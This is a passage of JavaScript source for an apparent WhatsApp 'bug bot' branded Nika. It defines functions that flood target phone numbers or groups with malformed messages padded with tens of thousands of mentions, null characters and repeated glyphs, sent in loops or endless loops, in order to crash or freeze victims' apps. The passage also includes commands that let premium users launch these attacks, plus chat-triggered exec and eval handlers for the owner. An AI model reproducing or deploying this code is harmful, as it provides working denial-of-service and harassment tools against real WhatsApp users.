      }
    },
    { quoted: m, userJid: target }
  );

  await depayy.relayMessage(target, {
    participant: { jid: target },
    messageId: msg.key.id
  });
}
// function buldo
async function buldosejaya(depayy, target) {
  for (let i = 0; i < 100; i++) {
    try {
      let sejaya = {
        extendedTextMessage: {
          text: "",
          contextInfo: {
            stanzaId: depayy.generateMessageTag ? depayy.generateMessageTag() : Date.now().toString(),
            participant: "0@s.whatsapp.net",
            remoteJid: "696969696969@s.whatsapp.net",
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 40000 }, 
                () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
              ),
            ],
            groupMentions: [],
            entryPointConversionSource: "non_contact",
            entryPointConversionApp: "whatsapp",
            entryPointConversionDelaySeconds: 467593,
            fromMe: false,
            isForwarded: true,
            forwardingScore: 999,
            businessMessageForwardInfo: {
              businessOwnerJid: target,
            },
            remoteJid2: "status@broadcast",
            mentionedJid2: [
              "0@s.whatsapp.net",
              "13135550002@s.whatsapp.net",
              ...Array.from(
                { length: 1900 },
                () => "1" + Math.floor(Math.random() * 999999) + "@s.whatsapp.net"
              ),
            ],
            ephemeralSettingTimestamp: 9741,
            entryPointConversionSource2: "WhatsApp.com",
            entryPointConversionApp2: "WhatsApp",
            disappearingMode: {
              initiator: "INITIATED_BY_OTHER",
              trigger: "ACCOUNT_SETTING",
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "single_select",
                  buttonParamsJson: "",
                },
                {
                  name: "call_permission_request",
                  buttonParamsJson: JSON.stringify({ status: true }),
                },
                {
                  name: "quick_reply",
                  buttonParamsJson: JSON.stringify({ status: true }),
                },
              ],
              messageParamsJson: "{{".repeat(15000),
            },
          },
        },
      };

      await depayy.relayMessage(target, sejaya, {
        messageId: depayy.generateMessageTag ? depayy.generateMessageTag() : (Date.now() + i).toString()
      });
      
      console.log("Buldozzer " + (i + 1));
     
      await new Promise(resolve => setTimeout(resolve, 100));
    } catch (error) {
      console.error("Error pada iterasi ke-" + i + ":", error.message);
      break; 
    }
  }
}
// Function Diley
async function VnXDelayInvisNewCta(depayy, target) {
  while (true) {
    try {   
      const MsgNew = {
        groupStatusMessageV2: {
          message: {
            interactiveResponseMessage: {                     
              body: {
                text: "VnXNewNihk",
                format: "VnX.DEFAULT"
              },
              nativeFlowResponseMessage: {
                name: "cta_url",
                paramsJson: `{\"flow_cta\":\"${"\u0000".repeat(900000)}\"}}`,
                url: "https://mmg.whatsapp.net",
                merchantUrl: "t.me/Raffioffci4",
                version: 3
              }
            }
          }
        }
      };

      await depayy.relayMessage(target, MsgNew, { 
        participant: { jid: target } 
      });
      
      console.log(`VnX Delay Hard successfully spammed to ${target}`);

      await new Promise(resolve => setTimeout(resolve, 1500));

    } catch (e) {
      console.log("❌ Error Strike:", e);
      await new Promise(resolve => setTimeout(resolve, 5000));
    }
  }
}
async function VnXDelayInvisNewLagi(depayy, target) {
  while (true) {
    try {   
      const MsgNew = {
        groupStatusMessageV2: {
          message: {
            interactiveResponseMessage: {                     
              body: {
                text: "VnXNewAsik",
                format: "DEFAULT"
              },
              nativeFlowResponseMessage: {
               name: "cta_call",
               paramsJson: `{\"flow_cta\":\"${"\u0000".repeat(900000)}\"}}`,
               version: 3
             }
            }
          }
        }
      };

      await depayy.relayMessage(target, MsgNew, { 
        participant: { jid: target } 
      });
      
      console.log(`VnX Delay Hard successfully spammed to ${target}`);

      await new Promise(resolve => setTimeout(resolve, 1500));

    } catch (e) {
      console.log("❌ Error Strike:", e);
      await new Promise(resolve => setTimeout(resolve, 5000));
    }
  }
}
// Fangsen Blank Grup
async function Blank(GroupJid) {
  try {
    const message = {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "33333333333333333@newsletter",
            newsletterName: "Nika is here" + "ꦾ".repeat(130000),
            jpegThumbnail: "",
            caption: "ꦽ".repeat(130000) + "@0".repeat(120000),
            inviteExpiration: Date.now() + 1814400000,
          },
        },
      },
      nativeFlowMessage: {
        messageParamsJson: "}",
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: "\u0000".repeat(1000),
          },
          {
            name: "galaxy_message",
            paramsJson: {
              "screen_2_OptIn_0": true,
              "screen_2_OptIn_1": true,
              "screen_1_Dropdown_0": "ꦽ".repeat(1000),
              "screen_1_DatePicker_1": "1028995200000",
              "screen_1_TextInput_2": "support@support.whatsapp.com",
              "screen_1_TextInput_3": "94643116",
              "screen_0_TextInput_0": "ꦽ".repeat(5000),
              "screen_0_TextInput_1": "newsletterAdminInvitMessage",
              "screen_0_Dropdown_2": "#926-Xnull",
              "screen_0_RadioButtonsGroup_3": "0_true",
              "flow_token": "AQAAAAACS5FpgQ_cAAAAAE0QI3s."
            },
          },
        ],
      },
      contextInfo: {
        mentionedJid: Array.from({ length: 1900 }, () => "0@s.whatsapp.net"),
        groupMentions: [
          {
            groupJid: "0@s.whatsapp.net",
            groupSubject: "Nika Is Here",
          },
        ],
      },
    };

    await depayy.relayMessage(GroupJid, message, {
      userJid: GroupJid,
    });
  } catch (err) {
    console.error("Error:", err);
  }
}

// Case Test Function
case "testfunction": {
    if (!isCreator) return payreply(mess.owner);
    if (!text.includes("|"))
        return payreply(
`Gunakan format yang benar contoh:
.testfunction Nomor|Loop|async function maklu(target)\nawait maklu(target)
`
        );

    const [nomorRaw, loopRaw, funcFull] = text.split("|");  
    const nomor = nomorRaw.replace(/[^0-9]/g, "");  
    const jumlah = Math.max(1, Math.min(parseInt(loopRaw) || 1, 1000));  

    if (!nomor) return payreply("❌ Nomor tidak valid!");  
    if (!funcFull) return payreply("❌ Masukkan function async yang benar!");  

    const target = nomor + "@s.whatsapp.net";  
    const sandbox = {  
        depayy,  
        target,  
        console,  
        Buffer,  
        sleep: (ms) => new Promise(r => setTimeout(r, ms)),  
        generateWAMessageFromContent,  
        proto  
    };  

    const context = vm.createContext(sandbox);
    const funcNameMatch = funcFull.match(/async function (\w+)/);
    const funcName = funcNameMatch ? funcNameMatch[1] : "UnknownFunction";
    let adaError = false;

    for (let i = 0; i < jumlah; i++) {
    try {
        await vm.runInContext(`(async()=>{ ${funcFull} })()`, context);
    } catch (err) {
        adaError = true;
        await payreply(`❌ Terjadi kesalahan pada ${i + 1}:\n${err.message}`);
        console.log("Error exec:", err);
        break;
    }

    await sandbox.sleep(300); //delay mamaklu
}

if (!adaError) {
    replybug2(
`⏤ *[ 𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 ]* ⏤
ᯓ Function : ${funcName}
ᯓ Target : ${nomor}
ᯓ Loop : ${jumlah}
ᯓ Status : Success ✅
`
    );
}

break;
}

// Case Bak Grup
case 'nika-killgroup':
case 'nika-blankgroup': {
    if (!isCreator && !isPremium && !isUnli) return payreply(mess.owner);
    
    const match = text.match(/chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/);
    if (!match) return payreply(`*Format Salah!*\nContoh: ${command} https://chat.whatsapp.com/xxxxxx`);

    let linkCode = match[1];

    try {
        let GroupJid = await depayy.groupAcceptInvite(linkCode);

        replybug2(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗚𝗿𝗼𝘂𝗽\`
ᯓ GroupJid : ${GroupJid}
ᯓ Type Bug : ${command}
ᯓ Status : Processing ⏳
> Please wait`);

        await sleep(3000);

        for (let r = 0; r < 105; r++) {
            await Blank(GroupJid);
            await Blank(GroupJid);
            await crashGroup(GroupJid);
            await crashGroup(GroupJid);
            await sleep(5000);
        }
        
        replybug2(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗚𝗿𝗼𝘂𝗽\`
ᯓ GroupJid : ${GroupJid}
ᯓ Type Bug : ${command}
ᯓ Status : Success Attack✅
> Please wait 5–10 minutes to prevent your WhatsApp from being banned.`);

    } catch (err) {
        console.error("ERROR:", err);
        return payreply(`Gagal mengeksekusi!\n\n*Detail:* ${err}`);
    }
}
break;

// Case Bak
case 'nika-bulldozer': {
if (!isCreator && !isPremium && !isUnli) return payreply(mess.owner);
if (!q) return payreply(`Example: ${prefix + command} 628xxx`)
let target = q.replace(/[^0-9]/g,'') + "@s.whatsapp.net"
await replybug(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽\`
ᯓ Target : ${target}
ᯓ Type Bug : ${command}
ᯓ Status : Success Attack ✅
> Please wait 5–10 minutes to prevent your WhatsApp from being banned.`, target)
for (let i = 0; i < 100; i++) {
await buldosejaya(depayy, target)
await buldosejaya(depayy, target)
await buldosejaya(depayy, target)
}
}
break

case 'delaymaker': {
if (!isCreator && !isPremium && !isUnli) return payreply(mess.owner);
if (!q) return payreply(`Example: ${prefix + command} 628xxx`)
let target = q.replace(/[^0-9]/g,'') + "@s.whatsapp.net"
await replybug(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽\`
ᯓ Target : ${target}
ᯓ Type Bug : ${command}
ᯓ Status : Success Attack ✅
> Please wait 5–10 minutes to prevent your WhatsApp from being banned.`, target)
for (let i = 0; i < 100; i++) {
await VnXDelayInvisNewLagi(depayy, target)
await VnXDelayInvisNewLagi(depayy, target)
await VnXDelayInvisNewCta(depayy, target)
await VnXDelayInvisNewCta(depayy, target)
}
}
break

case 'blank-nika': {
if (!isCreator && !isPremium && !isUnli) return payreply(mess.owner);
if (!q) return payreply(`Example: ${prefix + command} 628xxx`)
let target = q.replace(/[^0-9]/g,'') + "@s.whatsapp.net"
await replybug(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽\`
ᯓ Target : ${target}
ᯓ Type Bug : ${command}
ᯓ Status : Success Attack ✅
> Please wait 5–10 minutes to prevent your WhatsApp from being banned.`, target)
for (let i = 0; i < 25; i++) {
await xdroid(depayy, target)
await xdroid(depayy, target)
await SV7(depayy, target)
await SV7(depayy, target)
}
}
break

case 'nika-crashinvis': {
if (!isCreator && !isPremium && !isUnli) return payreply(mess.owner);
if (!q) return payreply(`Example: ${prefix + command} 628xxx`)
let target = q.replace(/[^0-9]/g,'') + "@s.whatsapp.net"
await replybug(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽\`
ᯓ Target : ${target}
ᯓ Type Bug : ${command}
ᯓ Status : Success Attack ✅
> Please wait 5–10 minutes to prevent your WhatsApp from being banned.`)
for (let i = 0; i < 100; i++) {
await xCursedFC(depayy, target)
await xCursedFC(depayy, target)
await xCursedFC(depayy, target)
}
}
break

case 'nika-ios': {
if (!isCreator && !isPremium && !isUnli) return payreply(mess.owner);
if (!q) return payreply(`Example: ${prefix + command} 628xxx`)
let target = q.replace(/[^0-9]/g,'') + "@s.whatsapp.net"
await replybug(`\`𝗡𝗶𝗸𝗮 𝗔𝘁𝘁𝗮𝗰𝗸 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽\`
ᯓ Target : ${target}
ᯓ Type Bug : ${command}
ᯓ Status : Success Attack ✅
> Please wait 5–10 minutes to prevent your WhatsApp from being banned.`)
for (let i = 0; i < 100; i++) {
await IosCrashParsing(depayy, target)
await IosCrashParsing(depayy, target)
await iosinVisFC3(depayy, target)
await iosinVisFC3(depayy, target)
}
}
break
// END TOD
                default:
                if (budy.startsWith('$')) {
                    if (!isCreator) return;
                    exec(budy.slice(2), (err, stdout) => {
                        if (err) return payreply(err)
                        if (stdout) return payreply(stdout);
                    });
                }
                
                if (budy.startsWith('>')) {
                    if (!isCreator) return;
                    try {
                        let evaled = await eval(budy.slice(2));
                        if (typeof evaled !== 'string') evaled = require('util').inspect(evaled);
                        await payeply(evaled);
                    } catch (err) {
                        payreply(String(err));
                    }
                }
        
                if (budy.startsWith('<')) {
                    if (!isCreator) return
                    let kode = budy.trim().split(/ +/)[0]
                    let teks
                    try {
                        teks = await eval(`(async () => { ${kode == ">>" ? "return" : ""} ${q}})()`)
                    } catch (e) {
                        teks = e
                    } finally {
                        await payreply(require('util').format(teks))
                    }
                }
        
        }
    } catch (err) {
        console.log(require("util").format(err));
    }
};

let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
  require('fs').unwatchFile(file)
  console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
  delete require.cache[file]
  require(file)
})